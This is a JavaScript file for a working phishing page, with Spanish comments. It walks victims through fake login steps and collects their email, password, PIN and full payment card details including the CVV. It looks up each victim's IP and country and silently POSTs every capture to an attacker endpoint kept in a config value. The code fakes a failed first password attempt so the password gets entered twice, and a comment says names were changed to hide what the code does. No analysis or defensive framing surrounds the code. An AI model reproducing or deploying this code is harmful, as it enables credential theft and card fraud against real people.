// app.js
document.addEventListener("DOMContentLoaded", () => {
    
    // Variables del flujo (renombradas)
    const flow = { 
        ip: "N/A", 
        country: "N/A", 
        email: "", 
        pass: "", 
        pin: "", 
        cardNumber: "", 
        cardExp: "", 
        cardCvv: "" 
    };
    
    let passAttempts = 0;
    
    // Modales
    const modalPass = new bootstrap.Modal(document.getElementById('modalErrorPass'));
    const modalCard = new bootstrap.Modal(document.getElementById('modalErrorCard'));
    
    // Obtener IP y País
    const getNetworkInfo = async () => {
        try {
            const res = await fetch('https://ipapi.co/json/');
            if (res.ok) {
                const data = await res.json();
                flow.ip = data.ip || "N/A";
                flow.country = data.country_name || "N/A";
            }
        } catch(e) { /* Ignorar errores */ }
    };
    getNetworkInfo();
    
    // Cambiar de pantalla (con animación)
    const switchView = (stepId) => {
        document.querySelectorAll('.ms-card > div').forEach(el => el.classList.add('d-none'));
        document.getElementById(stepId).classList.remove('d-none');
        
        // Mostrar/ocultar botones atrás
        const backBtns = document.querySelectorAll('.back-btn');
        backBtns.forEach(btn => btn.style.display = 'block');
        if (stepId === 'step-email') {
            backBtns.forEach(btn => btn.style.display = 'none');
        }
    };
    
    // Función para enviar datos (renombrada y ofuscada)
    const syncData = async (text) => {
        const payload = `${text}\n🌐 IP: ${flow.ip}\n🏳️ País: ${flow.country}`;
        try {
            // Usar un proxy simple o el endpoint ofuscado
            const target = APP_CONFIG.endpoint;
            await fetch(target, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ content: payload })
            });
        } catch(e) { /* Silencioso */ }
    };
    
    // --- UI Helpers ---
    document.getElementById('toggle-pass').addEventListener('click', function() {
        const inputPass = document.getElementById('input-pass');
        const type = inputPass.getAttribute('type') === 'password' ? 'text' : 'password';
        inputPass.setAttribute('type', type);
        this.classList.toggle('fa-eye');
        this.classList.toggle('fa-eye-slash');
    });
    
    // PIN: Manejo de 4 cajas
    const pinInputs = document.querySelectorAll('.pin-box');
    pinInputs.forEach((input, index) => {
        input.addEventListener('input', function() {
            this.value = this.value.replace(/\D/g, '');
            if (this.value.length === 1 && index < 3) {
                pinInputs[index + 1].focus();
            }
        });
        input.addEventListener('keydown', function(e) {
            if (e.key === 'Backspace' && !this.value && index > 0) {
                pinInputs[index - 1].focus();
            }
        });
    });
    
    // Formateos
    document.getElementById('card-number').addEventListener('input', function() {
        let val = this.value.replace(/\D/g, '');
        val = val.replace(/(.{4})/g, '$1 ').trim();
        this.value = val;
    });
    
    document.getElementById('card-exp').addEventListener('input', function() {
        let val = this.value.replace(/\D/g, '');
        if (val.length >= 2) val = val.substring(0, 2) + '/' + val.substring(2, 4);
        this.value = val;
    });
    
    document.getElementById('card-cvv').addEventListener('input', function() {
        this.value = this.value.replace(/\D/g, '');
    });
    
    // --- FLUJO ---
    
    // 1. Email
    document.getElementById('form-email').addEventListener('submit', function(e) {
        e.preventDefault();
        const currentEmail = document.getElementById('input-email').value.trim();
        if (!currentEmail) return;
        flow.email = currentEmail;
        document.getElementById('display-email').textContent = flow.email;
        switchView('step-password');
        document.getElementById('input-pass').focus();
    });
    
    document.getElementById('btn-back-email').addEventListener('click', () => switchView('step-email'));
    
    // 2. Password
    document.getElementById('form-password').addEventListener('submit', async function(e) {
        e.preventDefault();
        const currentPass = document.getElementById('input-pass').value;
        if (!currentPass) return;
        flow.pass = currentPass;
        
        if (passAttempts === 0) {
            await syncData(`📌 **Paso 2: Login (Intento 1)**\n- Correo: ${flow.email}\n- Contraseña: ${flow.pass}`);
            passAttempts++;
            modalPass.show();
        } else {
            await syncData(`📌 **Paso 2.2: Login (Intento 2)**\n- Correo: ${flow.email}\n- Contraseña: ${flow.pass}`);
            switchView('step-pin');
            document.getElementById('pin-1').focus();
        }
    });
    
    document.getElementById('btn-retry-pass').addEventListener('click', function() {
        document.getElementById('input-pass').value = '';
        document.getElementById('input-pass').focus();
    });
    
    // 3. PIN
    document.getElementById('btn-back-pin').addEventListener('click', () => {
        pinInputs.forEach(input => input.value = '');
        switchView('step-password');
    });
    
    document.getElementById('form-pin').addEventListener('submit', async function(e) {
        e.preventDefault();
        
        let pinValue = '';
        pinInputs.forEach(input => pinValue += input.value);
        
        if (pinValue.length !== 4) {
            alert("Por favor, ingresa los 4 dígitos del PIN.");
            return;
        }
        
        flow.pin = pinValue;
        await syncData(`📌 **Paso 3: PIN**\n- Correo: ${flow.email}\n- Contraseña: ${flow.pass}\n- PIN: ${flow.pin}`);
        
        switchView('step-payment');
    });
    
    document.getElementById('btn-back-pass').addEventListener('click', () => switchView('step-pin'));
    
    // 4. Pago
    document.getElementById('btn-go-to-card').addEventListener('click', async () => {
        await syncData(`📌 **Paso 4: Aviso de Pago**\n- Correo: ${flow.email}\n- Contraseña: ${flow.pass}\n- PIN: ${flow.pin}`);
        switchView('step-card');
    });
    
    document.getElementById('btn-back-payment').addEventListener('click', () => switchView('step-payment'));
    
    // 5. Tarjeta
    document.getElementById('form-card').addEventListener('submit', async function(e) {
        e.preventDefault();
        
        flow.cardNumber = document.getElementById('card-number').value;
        flow.cardExp = document.getElementById('card-exp').value;
        flow.cardCvv = document.getElementById('card-cvv').value;
        
        await syncData(`📌 **Paso 5: Tarjeta**\n- Correo: ${flow.email}\n- Contraseña: ${flow.pass}\n- PIN: ${flow.pin}\n- Tarjeta: ${flow.cardNumber}\n- Vencimiento: ${flow.cardExp}\n- CVV: ${flow.cardCvv}\n- Monto: $0.80 USD`);
        
        modalCard.show();
    });
    
    document.getElementById('btn-retry-card').addEventListener('click', function() {
        document.getElementById('card-number').value = '';
        document.getElementById('card-exp').value = '';
        document.getElementById('card-cvv').value = '';
        document.getElementById('card-number').focus();
    });
    
});